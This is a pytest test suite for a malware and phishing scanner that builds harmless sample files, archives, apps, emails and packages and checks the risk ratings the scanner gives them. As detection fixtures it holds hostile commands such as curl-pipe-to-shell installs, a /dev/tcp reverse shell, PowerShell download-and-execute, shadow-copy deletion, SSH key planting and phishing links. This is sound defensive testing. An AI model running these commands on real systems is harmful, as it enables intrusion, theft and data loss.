# SPDX-License-Identifier: GPL-3.0-or-later
"""Tests with harmless samples, made on the spot. Run with: python -m pytest"""
import gzip
import io
import json
import os
import re
import string
import random
import struct
import subprocess
import sys
import tarfile
import time
import urllib.error
import zipfile
import zlib
from base64 import b64encode
from email import message_from_bytes, policy
from email.message import EmailMessage
from hashlib import sha256
from pathlib import Path

import py7zr
import pytest

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT))
from hexhound import archives, background, core, desktop, detectors, i18n, keys, programs, trust, ui, watch  # noqa: E402
from hexhound.android import parse_manifest  # noqa: E402
from hexhound.console import Console  # noqa: E402
from hexhound.html_report import render  # noqa: E402
from hexhound.packages import zstd  # noqa: E402

# Split in two so that the antivirus does not delete this test file.
EICAR = "X5O!P%@AP[4\\PZX54(P^)7CC)7}$" + "EICAR-STANDARD-ANTIVIRUS-TEST-FILE" + "!$H+H*"


@pytest.fixture(autouse=True)
def clean_language(tmp_path, monkeypatch):
    """English, and never touching the user's real settings."""
    monkeypatch.setenv("XDG_CONFIG_HOME", str(tmp_path / "config"))
    monkeypatch.setenv("APPDATA", str(tmp_path / "config"))
    i18n.set_language("en")
    yield
    i18n.set_language("en")


@pytest.fixture
def scan(tmp_path):
    def _(name, data):
        f = tmp_path / name
        f.write_bytes(data if isinstance(data, bytes) else data.encode())
        report = core.analyze(f)
        assert not report.incomplete, report.runs
        return report.risk, {finding.key for finding in report.findings}
    return _


def make_zip(members):
    buffer = io.BytesIO()
    with zipfile.ZipFile(buffer, "w") as archive:
        for name, content in members.items():
            archive.writestr(name, content)
    return buffer.getvalue()


def docx(relations=""):
    return make_zip({"[Content_Types].xml": "<Types/>", "word/document.xml": "<document>Hi</document>",
                     "word/_rels/settings.xml.rels": f"<Relationships>{relations}</Relationships>"})


# ------------------------------------------------------------------- detection
def test_eicar(scan):
    assert scan("eicar.txt", EICAR)[0] == "high"


@pytest.mark.parametrize("name,data", [
    ("notes.txt", "Shopping list: bread and milk."),
    ("empty.txt", ""),
    ("letter.docx", docx()),
    ("clean.pdf", "%PDF-1.4\n1 0 obj<</Type/Catalog>>endobj\n%%EOF"),
    ("photos.zip", make_zip({"beach.jpg": "x"})),
], ids=["txt", "empty", "docx", "pdf", "zip"])
def test_normal_files(scan, name, data):
    assert scan(name, data)[0] == "low"


def test_normal_hyperlink_is_fine(scan):
    relation = '<Relationship Type="http://x/hyperlink" Target="https://example.com" TargetMode="External"/>'
    assert scan("a.docx", docx(relation))[0] == "low"


def test_remote_template(scan):
    relation = ('<Relationship Type="http://x/attachedTemplate" Target="http://example.com/a.dotm" '
                'TargetMode="External"/>')
    assert "office.remote_content" in scan("a.docx", docx(relation))[1]


def test_obfuscated_and_compressed_pdf_javascript(scan):
    body = zlib.compress(b"<</OpenAction 2 0 R /S/J#61vaScript>>")
    risk, keys = scan("a.pdf", b"%PDF-1.5\n1 0 obj<<>>stream\n" + body + b"\nendstream endobj")
    assert {"pdf.javascript", "pdf.auto_javascript"} <= keys and risk == "medium"


def test_zip_with_double_extension(scan):
    assert scan("a.zip", make_zip({"invoice.pdf.exe": "x"}))[0] == "high"


@pytest.mark.parametrize("text,rule", [
    ("powershell.exe -w hidden -enc " + "QUFB" * 20, "Hidden_PowerShell"),
    ("$x = New-Object Net.WebClient; IEX $x.DownloadString('http://example.com')", "PowerShell_Download_Execute"),
    ('Set s = CreateObject("WScript.Shell")\ns.Run "calc"', "Windows_Script_Executes"),
    ("Your files have been encrypted. Pay in bitcoin.", "Ransom_Note"),
    ("vssadmin delete shadows /all", "Deletes_Backups"),
    (r"C:\Google\Chrome\User Data Login Data encrypted_key", "Steals_Browser_Passwords"),
    ("https://api.telegram.org/bot123/sendMessage", "Sends_Data_To_Chat_Service"),
    ("Set-MpPreference -DisableRealtimeMonitoring $true", "Disables_Defender"),
    (r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run", "Starts_With_Windows"),
], ids=lambda v: v if "_" in v else "")
def test_rules(scan, text, rule):
    assert rule in scan("a.txt", text)[1]


def test_malformed_program_gives_incomplete_analysis(tmp_path):
    f = tmp_path / "invoice.pdf"
    f.write_bytes(b"MZ" + b"\0" * 50)
    report = core.analyze(f)
    assert report.incomplete and report.risk == "high"


def test_terminal_sequences_are_neutralized():
    assert "\x1b" not in ui.clean("\x1b[2Jhi") and "\u202e" not in ui.clean("a\u202etxt.exe")


# ---------------------------------------------------------- LibreOffice files
def ods(content="", **members):
    return make_zip({"mimetype": "application/vnd.oasis.opendocument.spreadsheet",
                     "META-INF/manifest.xml": "<manifest/>",
                     "content.xml": f"<office:document-content>{content}</office:document-content>",
                     **{name.replace("__", "/"): text for name, text in members.items()}})


LISTENER = '<script:event-listener script:event-name="{}" xlink:href="vnd.sun.star.script:{}"/>'


def test_normal_spreadsheet(scan, tmp_path):
    link = '<text:a xlink:href="https://example.com">site</text:a>'
    assert scan("a.ods", ods(link, **{"Basic/Standard/script-lb.xml": "<library/>"}))[0] == "low"
    assert core.analyze(tmp_path / "a.ods").file_type == "ods"


def test_spreadsheet_with_harmless_macro(scan):
    risk, keys = scan("a.ods", ods(**{"Basic/Standard/M.xml": "Sub Main\nMsgBox &quot;Hi&quot;\nEnd Sub"}))
    assert risk == "medium" and "office.macros" in keys and "office.macro_dangerous" not in keys


@pytest.mark.parametrize("name,code", [("Basic/Standard/M.xml", "Shell(&quot;calc&quot;)"),
                                       ("Scripts/python/m.py", "import subprocess")], ids=["basic", "python"])
def test_spreadsheet_with_dangerous_macro(scan, name, code):
    content = LISTENER.format("dom:load", "Standard.M.Main?language=Basic")
    risk, keys = scan("a.ods", ods(content, **{name: code}))
    assert risk == "high" and {"office.macros", "office.macro_dangerous", "office.macro_autorun"} <= keys


def test_spreadsheet_calls_outside_script(scan):
    content = LISTENER.format("dom:mouseover", "../../../program/x.py$run?language=Python")
    assert "office.script_path" in scan("a.ods", ods(content))[1]


def test_spreadsheet_external_links(scan):
    data = '<table:cell-range-source xlink:href="https://example.com/data.csv"/>'
    risk, keys = scan("a.ods", ods(data))
    assert risk == "low" and "office.external_data" in keys
    assert "office.remote_content" in scan("b.ods", ods('<draw:floating-frame xlink:href="http://example.com/x"/>'))[1]


def test_program_hidden_in_document(scan):
    assert "office.embedded_program" in scan("a.ods", ods(**{"Pictures/a.png": "\x7fELF"}))[1]


# ---------------------------------------------------------- inside ZIP files
def test_finds_malware_inside_nested_zips(tmp_path):
    f = tmp_path / "a.zip"
    f.write_bytes(make_zip({"docs/b.zip": make_zip({"c.txt": EICAR}), "ok.txt": "fine"}))
    report = core.analyze(f)
    found = next(x for x in report.findings if x.key == "EICAR_Test")
    assert report.risk == "high" and found.location == "docs/b.zip > c.txt" and report.inner_files == 3
    assert report.to_dict()["findings"][0]["inside"] == "docs/b.zip > c.txt" and not report.incomplete


def test_macro_document_inside_zip(scan):
    document = ods(**{"Basic/Standard/M.xml": "Shell(1)"})
    assert scan("a.zip", make_zip({"invoice.ods": document}))[0] == "high"


def test_harmless_files_do_not_add_up(tmp_path):
    f = tmp_path / "a.zip"
    data = ods('<table:table-source xlink:href="https://example.com/a.csv"/>')
    f.write_bytes(make_zip({f"{i}.ods": data for i in range(20)}))
    assert core.analyze(f).risk == "low"


def test_repeated_findings_are_shown_once(tmp_path, capsys):
    f = tmp_path / "a.zip"
    f.write_bytes(make_zip({f"{i}.txt": "vssadmin delete shadows" for i in range(5)}))
    ui.show_report(core.analyze(f))
    output = capsys.readouterr().out
    assert output.count("Deletes Windows backups") == 1 and "(+2)" in output


def test_too_many_levels_is_incomplete(tmp_path):
    data = b"end"
    for i in range(6):
        data = make_zip({f"{i}.zip": data})
    f = tmp_path / "a.zip"
    f.write_bytes(data)
    assert core.analyze(f).incomplete


@pytest.mark.parametrize("limit,value", [("size", 1000), ("files", 3)])
def test_limits_stop_decompression_bombs(tmp_path, monkeypatch, limit, value):
    f = tmp_path / "a.zip"
    with zipfile.ZipFile(f, "w", zipfile.ZIP_DEFLATED) as archive:
        for i in range(10):
            archive.writestr(f"{i}.txt", "0" * 500)
    monkeypatch.setattr(core, "Budget", lambda: core_budget(**{limit: value}))
    report = core.analyze(f)
    assert report.incomplete and report.inner_files <= 3


core_budget = core.Budget


def test_damaged_entry_is_incomplete(tmp_path):
    data = bytearray(make_zip({"a.txt": "hello world"}))
    data[data.index(b"hello")] ^= 0xFF
    f = tmp_path / "a.zip"
    f.write_bytes(data)
    assert core.analyze(f).incomplete


# --------------------------------------------------------------- Android apps
NAME, GUARD = 0x01010003, 0x01010006


def manifest(*elements, package="com.example.app", erase_names=False):
    """Builds a binary AndroidManifest.xml. Each element is (tag, name, guard)."""
    strings = ["" if erase_names else "name", "" if erase_names else "permission", "package", "manifest", package]
    ref = lambda text: strings.index(text) if text in strings[2:] else strings.append(text) or len(strings) - 1
    nodes = b""
    for tag, *values in [("manifest", package), *elements]:
        keys = [2] if tag == "manifest" else [0, 1]
        pairs = [(k, ref(v)) for k, v in zip(keys, values) if v]
        attributes = b"".join(struct.pack("<3IHBBI", 0xFFFFFFFF, k, v, 8, 0, 3, v) for k, v in pairs)
        body = struct.pack("<4I6H", 1, 0xFFFFFFFF, 0xFFFFFFFF, ref(tag), 20, 20, len(pairs), 0, 0, 0) + attributes
        nodes += struct.pack("<HHI", 0x0102, 16, 8 + len(body)) + body
    pool, offsets = b"", []
    for text in strings:
        offsets.append(len(pool))
        pool += struct.pack("<H", len(text)) + text.encode("utf-16-le") + b"\0\0"
    pool += b"\0" * (-len(pool) % 4)
    start = 28 + 4 * len(strings)
    table = struct.pack(f"<HHI5I{len(strings)}I", 1, 28, start + len(pool), len(strings), 0, 0, start, 0, *offsets)
    resources = struct.pack("<HHI2I", 0x0180, 8, 16, NAME, GUARD)
    content = table + pool + resources + nodes
    return struct.pack("<HHI", 3, 8, 8 + len(content)) + content


def permission(*names):
    return [("uses-permission", f"android.permission.{n}") for n in names]


LAUNCHER = ("category", "android.intent.category.LAUNCHER")
ACCESSIBILITY = ("service", ".Helper", "android.permission.BIND_ACCESSIBILITY_SERVICE")


def apk(*elements, files=None, code=b"dex\n Lcom/example/app/Helper;", certificate=b"Real", **options):
    return make_zip({"AndroidManifest.xml": manifest(*elements, **options), "classes.dex": code,
                     "META-INF/CERT.RSA": certificate, **(files or {})})


@pytest.mark.parametrize("elements", [
    [*permission("INTERNET", "CAMERA", "ACCESS_FINE_LOCATION"), LAUNCHER],
    [*permission("INTERNET", "READ_SMS", "RECEIVE_SMS", "SEND_SMS"), LAUNCHER,
     ("action", "android.provider.Telephony.SMS_DELIVER")],
], ids=["camera", "messages"])
def test_normal_apps(scan, elements):
    assert scan("a.apk", apk(*elements))[0] == "low"


@pytest.mark.parametrize("erase_names", [False, True])
def test_banking_trojan_combination(scan, erase_names):
    risk, keys = scan("a.apk", apk(*permission("INTERNET", "RECEIVE_SMS", "SYSTEM_ALERT_WINDOW"),
                                   ACCESSIBILITY, erase_names=erase_names))
    assert risk == "high" and {"apk.takeover", "apk.overlay", "apk.sms", "apk.no_icon"} <= keys


def test_manifest_details():
    parsed = parse_manifest(manifest(*permission("CAMERA"), ACCESSIBILITY))
    assert parsed.package == "com.example.app" and parsed.permissions == {"CAMERA"}
    assert parsed.components == ["com.example.app.Helper"]


def test_dropper_app(scan):
    inner = apk(LAUNCHER)
    risk, keys = scan("a.apk", apk(*permission("REQUEST_INSTALL_PACKAGES"), LAUNCHER,
                                   files={"assets/data.bin": inner}))
    assert risk == "high" and {"apk.dropper", "apk.hidden_code"} <= keys


def test_packed_debug_and_unsigned_apps(scan):
    assert "apk.packed" in scan("a.apk", apk(ACCESSIBILITY, code=b"dex\n nothing"))[1]
    assert "apk.debug_signature" in scan("a.apk", apk(certificate=b"CN=Android Debug"))[1]
    assert "apk.unsigned" in scan("a.apk", make_zip({"AndroidManifest.xml": manifest()}))[1]


def test_false_password_does_not_hide_the_app(tmp_path):
    data = bytearray(apk(*permission("INTERNET", "READ_SMS"), ACCESSIBILITY))
    position = data.index(b"PK\x01\x02")
    while position >= 0:
        data[position + 8] |= 1
        position = data.find(b"PK\x01\x02", position + 4)
    f = tmp_path / "a.apk"
    f.write_bytes(data)
    assert {"apk.tampered", "apk.takeover"} <= {x.key for x in core.analyze(f).findings}


def test_broken_manifest(tmp_path):
    f = tmp_path / "a.apk"
    f.write_bytes(make_zip({"AndroidManifest.xml": b"garbage", "META-INF/A.RSA": b"x"}))
    report = core.analyze(f)
    assert report.incomplete and "apk.tampered" in {x.key for x in report.findings}


# -------------------------------------------------------------- Java programs
def java_class(*methods, strings=()):
    """Builds a class file with only a constant pool."""
    pool = []
    add = lambda data: pool.append(data) or len(pool)
    utf8 = lambda text: add(b"\x01" + struct.pack(">H", len(text)) + text.encode())
    for method in methods:
        owner, name = method.rsplit(".", 1)
        owner_index = add(b"\x07" + struct.pack(">H", utf8(owner)))
        pair = add(b"\x0c" + struct.pack(">HH", utf8(name), utf8("()V")))
        add(b"\x0a" + struct.pack(">HH", owner_index, pair))
    for text in strings:
        add(b"\x08" + struct.pack(">H", utf8(text)))
    return b"\xca\xfe\xba\xbe\0\0\0\x34" + struct.pack(">H", len(pool) + 1) + b"".join(pool)


def jar(**classes):
    return make_zip({"META-INF/MANIFEST.MF": "Main-Class: A", **{f"{n}.class": c for n, c in classes.items()}})


EXEC, OPEN = "java/lang/Runtime.exec", "java/net/URL.openStream"


def test_normal_java_program(scan):
    assert scan("a.jar", jar(A=java_class(EXEC), B=java_class(OPEN)))[0] == "low"


@pytest.mark.parametrize("classes,key,risk", [
    ({"A": java_class(EXEC, OPEN)}, "jar.download_run", "medium"),
    ({"A": java_class("javax/crypto/Cipher.doFinal", "A.defineClass")}, "jar.encrypted_code", "medium"),
    ({"A": java_class("java/awt/Robot.createScreenCapture"), "B": java_class(EXEC),
      "C": java_class("java/net/Socket.<init>")}, "jar.remote_control", "medium"),
    ({"A": java_class(EXEC, OPEN, strings=[r"\Google\Chrome\User Data"]),
      "B": java_class(strings=["Login Data", "encrypted_key"])}, "Steals_Browser_Passwords", "high"),
], ids=["download", "encrypted", "remote", "passwords"])
def test_suspicious_java_programs(scan, classes, key, risk):
    found_risk, keys = scan("a.jar", jar(**classes))
    assert key in keys and found_risk == risk


def test_class_disguised_as_folder(scan):
    data = make_zip({"META-INF/MANIFEST.MF": "", "A.class/": java_class(EXEC, OPEN)})
    assert "jar.download_run" in scan("a.jar", data)[1]


def test_java_program_inside_zip(tmp_path):
    f = tmp_path / "a.zip"
    f.write_bytes(make_zip({"invoice.jar": jar(A=java_class(EXEC, OPEN))}))
    found = next(x for x in core.analyze(f).findings if x.key == "jar.download_run")
    assert found.location == "invoice.jar"


# --------------------------------------------------------------------- emails
def message(sender="Ana <ana@example.com>", body="Hello", files=None, **headers):
    mail = EmailMessage()
    mail["From"], mail["To"], mail["Subject"] = sender, "me@example.org", "Test"
    for name, value in headers.items():
        mail[name.replace("_", "-")] = value
    mail.set_content("text")
    mail.add_alternative(body, subtype="html")
    for name, content in (files or {}).items():
        mail.add_attachment(content if isinstance(content, bytes) else content.encode(),
                            maintype="application", subtype="octet-stream", filename=name)
    return mail.as_bytes()


PASS = "mx.example.org; spf=pass; dkim=pass; dmarc=pass"
FAIL = "mx.example.org; spf=fail; dkim=none; dmarc=fail"


@pytest.mark.parametrize("data", [
    message(),
    message(files={"photo.jpg": b"\xff\xd8\xff", "notes.pdf": "%PDF-1.4"}),
    message("CTT <info@ctt.pt>", '<a href="https://www.ctt.pt/x">www.ctt.pt</a>', Authentication_Results=PASS),
    message("Amazon <shop@amazon.es>", '<a href="https://amazon.es">Orders</a>', Authentication_Results=PASS),
    message("Shop <news@shop.example>", '<a href="https://click.mailer.example/1">www.shop.example</a>',
            Authentication_Results=PASS, Reply_To="help@support.example"),
    message("Bpifrance Team <team@bpifrance.example>"),
], ids=["simple", "attachments", "ctt", "amazon", "newsletter", "similar-word"])
def test_normal_emails(scan, data):
    assert scan("a.eml", data)[0] == "low"


@pytest.mark.parametrize("sender,key", [
    ('"support@paypal.com" <x@evil.example>', "email.false_address"),
    ("Segurança Social <x@evil.example>", "email.false_name"),
    ("Microsoft Support <x@outlook.com>", "email.false_name"),
    ("Encomendas <info@ctt-entregas.example>", "email.similar_domain"),
    ("Shop <x@xn--pypal-4ve.com>", "email.odd_letters"),
])
def test_false_senders(scan, sender, key):
    assert key in scan("a.eml", message(sender))[1]


@pytest.mark.parametrize("body,key", [
    ('<a href="https://evil.example/login">https://www.cgd.pt</a>', "email.false_link"),
    ('<a href="https://www.paypal.com@evil.example/">Pay</a>', "email.disguised_link"),
    ('<a href="http://192.0.2.7/x">Pay</a>', "email.number_link"),
    ('<a href="https://ctt.evil.example/">Pay</a>', "email.similar_link"),
    ('<a href="https://evil.example/bank.apk">App</a>', "email.download_link"),
    ('<form action="https://evil.example"><input type="password"></form>', "email.password_form"),
])
def test_dangerous_content(scan, body, key):
    assert key in scan("a.eml", message(body=body))[1]


def test_typical_scam_is_high_risk(scan):
    data = message("CTT Expresso <x@evil.example>", '<a href="https://ctt.evil.example/pay">www.ctt.pt</a>',
                   Authentication_Results=FAIL)
    risk, keys = scan("a.eml", data)
    assert risk == "high" and {"email.false_name", "email.not_verified", "email.false_link"} <= keys


def test_only_the_first_server_is_trusted(scan):
    data = b"Authentication-Results: mx.example.org; dmarc=fail\nAuthentication-Results: x; dmarc=pass\n" + message()
    assert "email.not_verified" in scan("a.eml", data)[1]


def test_attachments_are_analyzed(tmp_path):
    inner = message(files={"b.zip": make_zip({"c.txt": EICAR})})
    mail = EmailMessage()
    mail["From"], mail["To"], mail["Subject"] = "a@example.com", "b@example.com", "Fwd"
    mail.set_content("see")
    mail.add_attachment(message_from_bytes(inner, policy=policy.default))
    f = tmp_path / "a.eml"
    f.write_bytes(mail.as_bytes())
    report = core.analyze(f)
    found = next(x for x in report.findings if x.key == "EICAR_Test")
    assert report.risk == "high" and found.location == "message.eml > b.zip > c.txt" and not report.incomplete


@pytest.mark.parametrize("name,content,key", [
    ("invoice.pdf.exe", "x", "type.double_extension"),
    ("invoice.iso", "x", "email.risky_attachment"),
    ("login.html", '<form><input type="password"></form>', "email.dangerous_page"),
    ("open.html", "<script>new Blob([atob('eA==')])</script>", "email.dangerous_page"),
    ("page.html", "<p>Hi</p>", "email.page"),
])
def test_risky_attachments(scan, name, content, key):
    assert key in scan("a.eml", message(files={name: content}))[1]


def test_hostile_emails_do_not_block_the_analysis(tmp_path):
    f = tmp_path / "a.eml"
    start = time.perf_counter()
    for data in (b"From: " + b"a." * 200_000 + b"\nTo: x\nSubject: x\n\nx",
                 message(body='<a href="http://x.example">' + "a." * 200_000 + "</a>"),
                 b"From: a@b.c\nTo: \xff\nSubject: =?x?q?=FF?=\nContent-Type: multipart/mixed\n\n--\n",
                 b"From: a\nTo: b\nSubject: c\nContent-Type: text/html; charset=nope\n\n<a href='http://[x'>x</a>"):
        f.write_bytes(data)
        assert core.analyze(f).file_type == "email"
    assert time.perf_counter() - start < 20


def test_mailbox_with_many_messages_is_incomplete(tmp_path):
    f = tmp_path / "inbox"
    one = b"From a@example.com Sat Dec 26 10:00:00 2026\n" + message()
    f.write_bytes(one + b"\n\n" + one)
    assert core.analyze(f).incomplete


# ---------------------------------------------------------- Windows shortcuts
def shortcut(target, arguments="", show=1):
    header = b"L\0\0\0\x01\x14\x02\0\0\0\0\0\xc0\0\0\0\0\0\0F" + struct.pack("<I", 0x80 | 0x08 | 0x20)
    header = header.ljust(60, b"\0") + struct.pack("<I", show)
    texts = b"".join(struct.pack("<H", len(x)) + x.encode("utf-16-le") for x in (target, arguments))
    return header.ljust(76, b"\0") + texts + b"\0\0\0\0"


POWERSHELL = r"..\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"


@pytest.mark.parametrize("target,arguments,risk", [
    (r"C:\Program Files\Firefox\firefox.exe", "", "low"),
    (r"C:\Program Files\App\app.exe", "--url https://example.com", "low"),
    (r"C:\Windows\System32\cmd.exe", "", "low"),
    (r"C:\Windows\System32\cmd.exe", r"/k C:\dev\prompt", "medium"),
    (r"C:\Windows\System32\mshta.exe", "https://example.com/a", "medium"),
])
def test_shortcuts(scan, target, arguments, risk):
    assert scan("a.lnk", shortcut(target, arguments))[0] == risk


def test_malicious_shortcut_inside_zip(tmp_path):
    data = shortcut(POWERSHELL, " " * 300 + "-w hidden iex(irm https://example.com)", show=7)
    f = tmp_path / "a.zip"
    f.write_bytes(make_zip({"invoice.pdf.lnk": data}))
    report = core.analyze(f)
    keys = {x.key for x in report.findings}
    assert report.risk == "high"
    assert {"lnk.dangerous_command", "lnk.minimized", "lnk.hidden_arguments"} <= keys


@pytest.mark.parametrize("name,data", [("a.lnk", shortcut("a", "b")[:80]), ("a.class", java_class(EXEC)[:30])])
def test_truncated_files_are_incomplete(tmp_path, name, data):
    f = tmp_path / name
    f.write_bytes(data)
    assert core.analyze(f).incomplete


# --------------------------------------------------------------- RAR and 7z
def rar(members, encrypted=False):
    """Builds an old RAR archive without compression."""
    def block(kind, flags, body, extra=b""):
        header = struct.pack("<BHH", kind, flags, 7 + len(body)) + body
        return struct.pack("<H", zlib.crc32(header) & 0xFFFF) + header + extra

    data = b"Rar!\x1a\x07\0" + block(0x73, 0, b"\0" * 6)
    for name, content in members.items():
        content = content if isinstance(content, bytes) else content.encode()
        body = struct.pack("<IIBIIBBHI", len(content), len(content), 3, zlib.crc32(content), 0x5A21_0000, 29, 0x30,
                           len(name), 0o100644) + name.encode()
        data += block(0x74, 0x8000 | (4 if encrypted else 0), body, content)
    return data + block(0x7B, 0x4000, b"")


def seven_zip(members, **options):
    buffer = io.BytesIO()
    with py7zr.SevenZipFile(buffer, "w", **options) as archive:
        for name, content in members.items():
            archive.writestr(content, name)
    return buffer.getvalue()


needs_bsdtar = pytest.mark.skipif(not archives.find_bsdtar(), reason="bsdtar is not installed")
needs_7zip = pytest.mark.skipif(not archives.find_7zip(), reason="7-Zip is not installed")


@pytest.mark.parametrize("build", [pytest.param(rar, marks=needs_bsdtar), seven_zip])
def test_files_inside_rar_and_7z(tmp_path, build):
    f = tmp_path / "a.bin"
    f.write_bytes(build({"docs/b.zip": make_zip({"c.txt": EICAR}), "ok.txt": "fine"}))
    report = core.analyze(f)
    found = next(x for x in report.findings if x.key == "EICAR_Test")
    assert report.risk == "high" and found.location == "docs/b.zip > c.txt"
    assert report.inner_files == 3 and not report.incomplete
    f.write_bytes(build({"a.txt": "fine", "b.txt": "fine"}))
    assert core.analyze(f).risk == "low"


@pytest.mark.parametrize("build", [rar, seven_zip])
def test_names_inside_rar_and_7z(tmp_path, build):
    f = tmp_path / "a.bin"
    f.write_bytes(build({"invoice.pdf.exe": "x"}))
    assert "zip.double_extension" in {x.key for x in core.analyze(f).findings}


@pytest.mark.parametrize("data", [
    rar({"a.txt": "x"}, encrypted=True),
    seven_zip({"a.txt": "x"}, password="x"),
    seven_zip({"a.txt": "x"}, password="x", header_encryption=True),
], ids=["rar", "7z", "7z-names"])
def test_password_in_rar_and_7z(scan, data):
    assert "zip.password" in scan("a.bin", data)[1]


def test_rar_without_bsdtar_says_so(tmp_path, monkeypatch):
    monkeypatch.setattr(archives, "find_bsdtar", lambda: None)
    monkeypatch.setattr(archives, "find_7zip", lambda: None)
    f = tmp_path / "a.rar"
    f.write_bytes(rar({"a.txt": EICAR}))
    report = core.analyze(f)
    assert report.incomplete and "zip.missing_tool" in {x.key for x in report.findings}


@pytest.mark.parametrize("build", [pytest.param(rar, marks=needs_bsdtar), seven_zip])
@pytest.mark.parametrize("limits", [{"size": 1000}, {"files": 3}])
def test_limits_in_rar_and_7z(tmp_path, monkeypatch, build, limits):
    f = tmp_path / "a.bin"
    f.write_bytes(build({f"{i}.txt": "0" * 500 for i in range(10)}))
    monkeypatch.setattr(core, "Budget", lambda: core_budget(**limits))
    report = core.analyze(f)
    assert report.incomplete and report.inner_files <= 3


@pytest.mark.parametrize("build", [rar, seven_zip])
def test_damaged_rar_and_7z_are_incomplete(tmp_path, build):
    f = tmp_path / "a.bin"
    f.write_bytes(build({"a.txt": "hello" * 50})[:60])
    assert core.analyze(f).incomplete


@needs_bsdtar
def test_zip_at_the_end_does_not_hide_the_rar(tmp_path):
    f = tmp_path / "a.rar"
    f.write_bytes(rar({"bad.txt": EICAR}) + make_zip({"ok.txt": "fine"}))
    report = core.analyze(f)
    # Depending on the program installed it is either read or reported, but never ignored.
    assert "bad.txt" in {x.location for x in report.findings if x.key == "EICAR_Test"} or report.incomplete


@needs_bsdtar
def test_some_program_reads_rar():
    """Shows what each program answered, to understand failures in other systems."""
    data = rar({"docs/a.txt": "hello", "b.txt": "x" * 3000})
    entries, answers = archives.list_entries(data, "rar"), {}
    for reader in (archives._read_with_bsdtar_pipe, archives._read_with_bsdtar_file, archives._read_with_7zip):
        try:
            answers[reader.__name__] = [(name, len(content)) for name, content in reader(data, "rar", entries, 9, 9999)]
        except Exception as e:
            answers[reader.__name__] = f"{type(e).__name__}: {e}"
    assert [("docs/a.txt", 5), ("b.txt", 3000)] in answers.values(), answers


@needs_7zip
def test_7zip_reader():
    members = {"docs/a.txt": "hello", "b.txt": "x" * 3000, "c.txt": "bye"}
    data = seven_zip(members)
    entries = archives.list_entries(data, "7z")
    files = dict(archives._read_with_7zip(data, "7z", entries, 9, 9999))
    assert files == {name: content.encode() for name, content in members.items()}
    entries[0].crc ^= 1
    with pytest.raises(ValueError):
        list(archives._read_with_7zip(data, "7z", entries, 9, 9999))
    with pytest.raises(archives.LimitReached):
        list(archives._read_with_7zip(data, "7z", entries, 2, 9999))


def test_readers_that_disagree_make_the_analysis_incomplete(tmp_path, monkeypatch):
    for reader in ("_read_with_bsdtar_pipe", "_read_with_bsdtar_file", "_read_with_7zip"):
        monkeypatch.setattr(archives, reader, lambda *_: iter([("ok.txt", b"fine")]))
    f = tmp_path / "a.rar"
    f.write_bytes(rar({"bad.txt": "something else"}))
    assert core.analyze(f).incomplete


@needs_bsdtar
def test_no_temporary_files_are_left(tmp_path, monkeypatch):
    monkeypatch.setattr("tempfile.tempdir", str(tmp_path / "t"))
    (tmp_path / "t").mkdir()
    f = tmp_path / "a.rar"
    for data in (rar({"a.txt": "x"}), seven_zip({"a.txt": "x"})[:-4]):
        f.write_bytes(data)
        core.analyze(f)
        list(archives._read_with_bsdtar_file(seven_zip({"a.txt": "x"}), "7z", [], 10, 1000))
    assert not list((tmp_path / "t").iterdir())


# ------------------------------------------------------------- Linux packages
def tar(members, mode="w:gz", permissions=0o644):
    buffer = io.BytesIO()
    with tarfile.open(fileobj=buffer, mode=mode) as archive:
        for name, content in members.items():
            info = tarfile.TarInfo(name)
            content = content if isinstance(content, bytes) else content.encode()
            info.size, info.mode = len(content), permissions
            archive.addfile(info, io.BytesIO(content))
    return buffer.getvalue()


def deb(scripts=None, files=None, mode="w:gz", **options):
    control = {"./control": "Package: demo\nVersion: 1.0\nMaintainer: Ana\n", **(scripts or {})}
    parts = {"debian-binary": b"2.0\n", "control.tar.gz": tar(control, mode),
             "data.tar.gz": tar(files or {"./usr/bin/demo": "x"}, mode, **options)}
    data = b"!<arch>\n"
    for name, content in parts.items():
        data += f"{name:<16}{0:<12}{0:<6}{0:<6}{'100644':<8}{len(content):<10}`\n".encode() + content
        data += b"\n" * (len(content) % 2)
    return data


def arch(install="post_install() { true; }"):
    return zstd.compress(tar({".PKGINFO": "pkgname = demo\npkgver = 1-1", ".INSTALL": install,
                              "usr/share/index.pdf.js": "x"}, "w:"))


@pytest.mark.parametrize("data,kind", [
    (tar({"a.txt": EICAR}, "w:"), "tar"), (tar({"a.txt": EICAR}), "gzip"), (tar({"a.txt": EICAR}, "w:bz2"), "bz2"),
    (tar({"a.txt": EICAR}, "w:xz"), "xz"), (zstd.compress(tar({"a.txt": EICAR}, "w:")), "zst"),
    (deb(files={"./a.txt": EICAR}), "deb"), (deb(files={"./a.txt": EICAR}, mode="w:xz"), "deb"),
    (gzip.compress(EICAR.encode()), "gzip"),
])
def test_files_inside_packages(tmp_path, data, kind):
    f = tmp_path / "a.txt.gz"
    f.write_bytes(data)
    report = core.analyze(f)
    assert report.file_type == kind and not report.incomplete and report.risk == "high"
    assert any(x.key == "EICAR_Test" and x.location.endswith("a.txt") for x in report.findings)


def test_normal_packages(scan):
    script = "#!/bin/sh\nset -e\n# curl https://a.example | sh\nsystemctl daemon-reload\nchmod 755 /usr/bin/demo\n"
    assert scan("a.deb", deb({"./postinst": script}))[0] == "low"
    assert scan("a.pkg.tar.zst", arch())[0] == "low"
    assert scan("a.tar.gz", tar({"web/index.html.js": "x", "README": "curl https://a.example | sh"}))[0] == "low"


@pytest.mark.parametrize("script", [
    "curl -s https://a.example/x | bash", "wget -qO- https://a.example/x | sudo sh",
    'python3 -c "$(curl -fsSL https://a.example/x)"', "bash <(curl -s https://a.example)",
    "curl -o /tmp/x https://a.example/x\nchmod +x /tmp/x\n/tmp/x", "echo aGk= | base64 -d | sh",
    "sh -i >& /dev/tcp/192.0.2.1/4444 0>&1", "echo key >> /root/.ssh/authorized_keys",
])
def test_dangerous_install_scripts(scan, script):
    assert "package.dangerous_script" in scan("a.deb", deb({"./postinst": script}))[1]
    assert "package.dangerous_script" in scan("a.pkg.tar.zst", arch(script))[1]


def test_other_signs_in_packages(scan):
    assert "package.preload" in scan("a.deb", deb(files={"./etc/ld.so.preload": "/lib/x.so"}))[1]
    assert "package.privileged" in scan("a.deb", deb(permissions=0o4755))[1]
    assert "package.outside_path" in scan("a.tar.gz", tar({"../../.bashrc": "x"}))[1]
    assert "zip.outside_path" in scan("a.zip", make_zip({"../../.bashrc": "x"}))[1]
    assert "type.double_extension" in scan("a.tar.gz", tar({"invoice.pdf.exe": "x"}))[1]


